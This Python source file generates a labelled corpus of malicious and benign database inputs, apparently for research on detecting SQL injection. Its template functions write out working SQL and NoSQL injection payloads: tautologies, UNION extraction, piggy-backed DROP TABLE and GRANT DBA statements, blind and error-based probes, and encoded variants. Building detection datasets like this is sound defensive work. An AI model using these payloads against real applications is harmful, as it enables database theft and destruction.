"""
corpus.py - Deterministic, labelled corpus generator for SQL-injection research.

Produces a reproducible dataset of malicious and benign database inputs.
Every sample is generated from a documented attack-class template taxonomy
(tautology, union, piggy-backed, comment, boolean-blind, time-blind,
error-based, obfuscated/encoded) and from realistic benign application inputs
that deliberately include "hard negatives" (apostrophes in surnames, SQL
keywords used as ordinary English words) so that false-positive rate is
measured honestly.

Usage:
    python corpus.py --size 6000 --out ../results/corpus.csv
"""

from __future__ import annotations

import argparse
import csv
import random
from dataclasses import dataclass
from pathlib import Path

SEED = 42

# ---------------------------------------------------------------------------
# Vocabulary fragments used by the templates
# ---------------------------------------------------------------------------

TABLES = ["users", "accounts", "customers", "orders", "employees", "staff",
          "products", "invoices", "payments", "sessions", "admin_users"]
COLUMNS = ["id", "username", "user_name", "password", "passwd", "email",
           "salary", "card_no", "balance", "role_id", "status"]
META = ["all_tables", "user_tables", "all_tab_columns", "dual",
        "information_schema.tables", "v$version", "all_users"]
SLEEPS = ["DBMS_LOCK.SLEEP(5)", "DBMS_SESSION.SLEEP(3)", "SLEEP(5)",
          "WAITFOR DELAY '0:0:5'", "pg_sleep(5)"]
COMMENTS = ["--", "#", "/**/", "/*!*/", "-- -"]
FIRST = ["ahmad", "siti", "michael", "wei", "priya", "daniel", "nurul",
         "kumar", "chong", "farah", "ethan", "aisyah", "ravi", "mei"]
LAST = ["abdullah", "tan", "lim", "nair", "wong", "ibrahim", "rahman",
        "o'brien", "d'souza", "o'neill", "smith", "subramaniam"]
DOMAINS = ["gmail.com", "imail.sunway.edu.my", "outlook.com", "company.com.my"]
PRODUCTS = ["wireless mouse", "office chair", "steel pipe 40mm",
            "centrifugal pump", "A4 paper 80gsm", "usb-c cable 2m",
            "blower motor", "submersible pump", "laptop stand"]
CITIES = ["Puchong", "Petaling Jaya", "Johor Bahru", "Ipoh", "Kuching",
          "Kota Kinabalu", "Shah Alam", "Ara Damansara"]

# Hard-negative benign sentences: contain SQL keywords as English words.
HARD_NEGATIVES = [
    "please select the delivery option for my order",
    "the union representative will join the meeting",
    "I ordered 2 units or maybe 3 units, not sure",
    "drop by our office any time before 5pm",
    "update my address to the new one in Shah Alam",
    "insert the warranty card inside the box",
    "we need a union of both datasets for the report",
    "delete my old phone number from the record",
    "the table in the dining set is scratched",
    "where is my parcel now",
    "having trouble logging in since yesterday",
    "and also please call me back",
    "order by tomorrow if possible",
    "my name is O'Brien and my wife is D'Souza",
    "it's a 1=1 ratio mixing concrete and sand",
    "the admin said my account is fine",
    "exec summary of the proposal is attached",
    "char count of the description field is too small",
    "null values appear in the age column of my excel file",
    "sleep quality tracker app keeps crashing",
]

# Second tier of benign inputs: realistic application text that genuinely
# resembles attack traffic. These are the inputs that make false positives
# unavoidable in practice, and they are included so that the measured
# false-positive rate is not optimistic.
TECHNICAL_TEXT = [
    "SELECT * FROM orders returns nothing for my account, please check",
    "the report query is: select name, total from invoices -- is that right?",
    "error 1=1 appeared on screen after I clicked submit",
    "my tracking link is https://shop.example.com/t?id=90%20A&ref=select",
    "the part code is 0x1F-A220 and the other one is 0x2B-C118",
    "in the export file the column header is orderBy and it breaks Excel",
    "the API field is called selectAll and it must be true",
    "ticket #882 -- union negotiation minutes attached, please review",
    "I typed admin' by mistake in the username box and it logged me out",
    "quantity is 100% of the order; discount 20%27 was a typo",
    "the config line is: timeout=30; retries=3; log=on",
    "see attachment: drop_table_backup_procedure.docx",
    "the invoice shows 2 x pump (model PE-250) or 3 x pump (model PE-400)",
    "staff said to delete from the old folder and re-upload",
]


# ---------------------------------------------------------------------------
# Malicious payload templates, grouped by attack class
# ---------------------------------------------------------------------------

def _tautology(r: random.Random) -> str:
    left = r.choice(["' ", "\" ", "1 ", "admin' ", "x' "])
    op = r.choice(["OR", "or", "oR", "||"])
    cond = r.choice(["1=1", "'1'='1'", "1 = 1", "2>1", "'a'='a'",
                     "1 LIKE 1", "1 BETWEEN 1 AND 2"])
    tail = r.choice(["-- ", "#", "/*", "", "-- -"])
    return f"{left}{op} {cond} {tail}".strip()


def _union(r: random.Random) -> str:
    n = r.randint(2, 5)
    cols = ", ".join(r.choice(["NULL", "1", "'x'", r.choice(COLUMNS)])
                     for _ in range(n))
    tbl = r.choice(TABLES + META)
    pre = r.choice(["' ", "-1 ", "1' ", "0 "])
    kw = r.choice(["UNION SELECT", "UNION ALL SELECT", "union select",
                   "UNION/**/SELECT", "UNiOn SeLeCt"])
    return f"{pre}{kw} {cols} FROM {tbl} {r.choice(['-- ', '#', ''])}".strip()


def _piggyback(r: random.Random) -> str:
    stmt = r.choice([
        f"DROP TABLE {r.choice(TABLES)}",
        f"DELETE FROM {r.choice(TABLES)}",
        f"UPDATE {r.choice(TABLES)} SET {r.choice(COLUMNS)}='0'",
        f"INSERT INTO {r.choice(TABLES)} VALUES ('x','x')",
        "GRANT DBA TO attacker",
        "SHUTDOWN IMMEDIATE",
    ])
    return f"{r.choice(['1', chr(39) + 'x' + chr(39), 'abc'])}; {stmt}; --"


def _comment_based(r: random.Random) -> str:
    kw = r.choice(["SELECT", "UNION", "OR"])
    obf = r.choice([f"/**/{kw}/**/", f"/*!{kw}*/", f"{kw}/*comment*/",
                    f"{kw[:2]}/**/{kw[2:]}"])
    return f"admin'{r.choice([' ', '/**/'])}{obf} 1=1 --"


def _boolean_blind(r: random.Random) -> str:
    probe = r.choice([
        f"AND SUBSTR((SELECT {r.choice(COLUMNS)} FROM {r.choice(TABLES)} "
        f"WHERE ROWNUM=1),1,1)='a'",
        f"AND ASCII(SUBSTR(USER,1,1))>{r.randint(60, 120)}",
        f"AND (SELECT COUNT(*) FROM {r.choice(TABLES)})>{r.randint(0, 50)}",
        f"AND LENGTH((SELECT {r.choice(COLUMNS)} FROM {r.choice(TABLES)} "
        f"WHERE ROWNUM=1))={r.randint(4, 20)}",
    ])
    return f"{r.choice(['1', chr(39) + 'a'])} {probe} --"


def _time_blind(r: random.Random) -> str:
    s = r.choice(SLEEPS)
    pre = r.choice(["1' AND", "1 AND", "x' OR", "1); "])
    return f"{pre} {s} --"


def _error_based(r: random.Random) -> str:
    frag = r.choice([
        f"AND 1=UTL_INADDR.GET_HOST_NAME((SELECT {r.choice(COLUMNS)} "
        f"FROM {r.choice(TABLES)} WHERE ROWNUM=1))",
        "AND 1=CTXSYS.DRITHSX.SN(1,(SELECT USER FROM DUAL))",
        f"AND EXTRACTVALUE(1,CONCAT(0x5c,(SELECT {r.choice(COLUMNS)} "
        f"FROM {r.choice(TABLES)} WHERE ROWNUM=1)))",
        "AND 1=CONVERT(INT,(SELECT @@version))",
        "AND 1=1/0",
    ])
    return f"1' {frag} --"


def _obfuscated(r: random.Random) -> str:
    base = r.choice([
        "' OR 1=1 --",
        "' UNION SELECT NULL FROM DUAL --",
        "'; DROP TABLE users; --",
    ])
    style = r.randint(0, 4)
    if style == 0:  # URL encoding of the critical characters
        return (base.replace("'", "%27").replace(" ", "%20")
                    .replace("=", "%3D").replace(";", "%3B"))
    if style == 1:  # CHR() construction, Oracle dialect
        return ("' OR 'a'=CHR(97)||CHR(39)||CHR(39) OR "
                + r.choice(["1=1", "2=2"]) + " --")
    if style == 2:  # hexadecimal literal
        return f"' OR 0x31=0x31 -- {r.randint(1, 999)}"
    if style == 3:  # whitespace substitution
        return base.replace(" ", r.choice(["/**/", "%09", "+"]))
    return "".join(c.upper() if r.random() < 0.5 else c.lower() for c in base)


def _nosql_operator(r: random.Random) -> str:
    """NoSQL (MongoDB) operator-injection payloads."""
    return r.choice([
        '{"$ne": null}',
        '{"$gt": ""}',
        '{"username": {"$regex": "^adm"}}',
        '{"$where": "this.password.length > 0"}',
        '{"$where": "sleep(5000)"}',
        '{"password": {"$ne": 1}}',
        '{"$or": [{}, {"role": "admin"}]}',
        '{"$expr": {"$eq": [1, 1]}}',
        '{"username": "admin", "$comment": "bypass"}',
        '{"$function": {"body": "function(){return true}"}}',
    ])


ATTACK_CLASSES = [
    ("tautology", _tautology, 0.17),
    ("union", _union, 0.16),
    ("piggy_backed", _piggyback, 0.12),
    ("comment", _comment_based, 0.10),
    ("boolean_blind", _boolean_blind, 0.12),
    ("time_blind", _time_blind, 0.10),
    ("error_based", _error_based, 0.09),
    ("obfuscated", _obfuscated, 0.09),
    ("nosql_operator", _nosql_operator, 0.05),
]


# ---------------------------------------------------------------------------
# Benign input generators
# ---------------------------------------------------------------------------

def _benign(r: random.Random) -> tuple[str, str]:
    kind = r.random()
    if kind < 0.22:
        return "name", f"{r.choice(FIRST).title()} {r.choice(LAST).title()}"
    if kind < 0.40:
        return "email", (f"{r.choice(FIRST)}.{r.choice(LAST).replace(chr(39), '')}"
                         f"{r.randint(1, 99)}@{r.choice(DOMAINS)}")
    if kind < 0.54:
        return "numeric", str(r.randint(1, 999999))
    if kind < 0.68:
        return "address", (f"No {r.randint(1, 300)}, Jalan "
                           f"{r.choice(['PPU', 'Bestari', 'Mawar', 'SS2'])} "
                           f"{r.randint(1, 20)}, {r.choice(CITIES)}")
    if kind < 0.80:
        return "search", r.choice(PRODUCTS)
    if kind < 0.86:
        return "date", (f"{r.randint(1, 28):02d}/{r.randint(1, 12):02d}/"
                        f"{r.randint(1990, 2026)}")
    if kind < 0.94:
        return "free_text", r.choice(HARD_NEGATIVES)
    return "technical_text", r.choice(TECHNICAL_TEXT)


# ---------------------------------------------------------------------------
# Public API
# ---------------------------------------------------------------------------

@dataclass
class Sample:
    payload: str
    label: int          # 1 = malicious, 0 = benign
    attack_class: str   # attack class, or benign input kind


def _mutate(payload: str, r: random.Random) -> str:
    """Apply label-preserving surface variation so that the corpus is not a
    small set of near-duplicate templates. Only spacing, padding and
    identifier noise are changed; the injection semantics are untouched."""
    out = payload
    if r.random() < 0.35:                               # variable spacing
        out = out.replace(" ", " " * r.randint(1, 3))
    if r.random() < 0.25:                               # comment padding
        if out.rstrip().endswith("--"):
            out = out.rstrip() + " " + str(r.randint(10, 9999))
    if r.random() < 0.20:                               # alias noise
        out = out + f" AS t{r.randint(1, 99)}"
    if r.random() < 0.15:                               # quote style swap
        out = out.replace("'", '"', 1)
    if r.random() < 0.20:                               # leading parameter noise
        out = f"{r.choice(['id=', 'q=', 'user=', ''])}{out}"
    return out


def generate(size: int = 6000, malicious_ratio: float = 0.5,
             seed: int = SEED) -> list[Sample]:
    """Generate a deterministic labelled corpus of `size` samples."""
    r = random.Random(seed)
    n_mal = int(size * malicious_ratio)
    n_ben = size - n_mal

    names = [c[0] for c in ATTACK_CLASSES]
    weights = [c[2] for c in ATTACK_CLASSES]
    funcs = {c[0]: c[1] for c in ATTACK_CLASSES}

    out: list[Sample] = []
    for _ in range(n_mal):
        cls = r.choices(names, weights=weights, k=1)[0]
        out.append(Sample(_mutate(funcs[cls](r), r), 1, cls))
    for _ in range(n_ben):
        kind, text = _benign(r)
        out.append(Sample(text, 0, kind))

    r.shuffle(out)
    return out


def write_csv(samples: list[Sample], path: str | Path) -> None:
    path = Path(path)
    path.parent.mkdir(parents=True, exist_ok=True)
    with path.open("w", newline="", encoding="utf-8") as fh:
        w = csv.writer(fh)
        w.writerow(["payload", "label", "attack_class"])
        for s in samples:
            w.writerow([s.payload, s.label, s.attack_class])


if __name__ == "__main__":
    ap = argparse.ArgumentParser()
    ap.add_argument("--size", type=int, default=6000)
    ap.add_argument("--seed", type=int, default=SEED)
    ap.add_argument("--out", default="../results/corpus.csv")
    a = ap.parse_args()
    smp = generate(a.size, seed=a.seed)
    write_csv(smp, a.out)
    mal = sum(s.label for s in smp)
    print(f"wrote {len(smp)} samples to {a.out} "
          f"({mal} malicious / {len(smp) - mal} benign)")
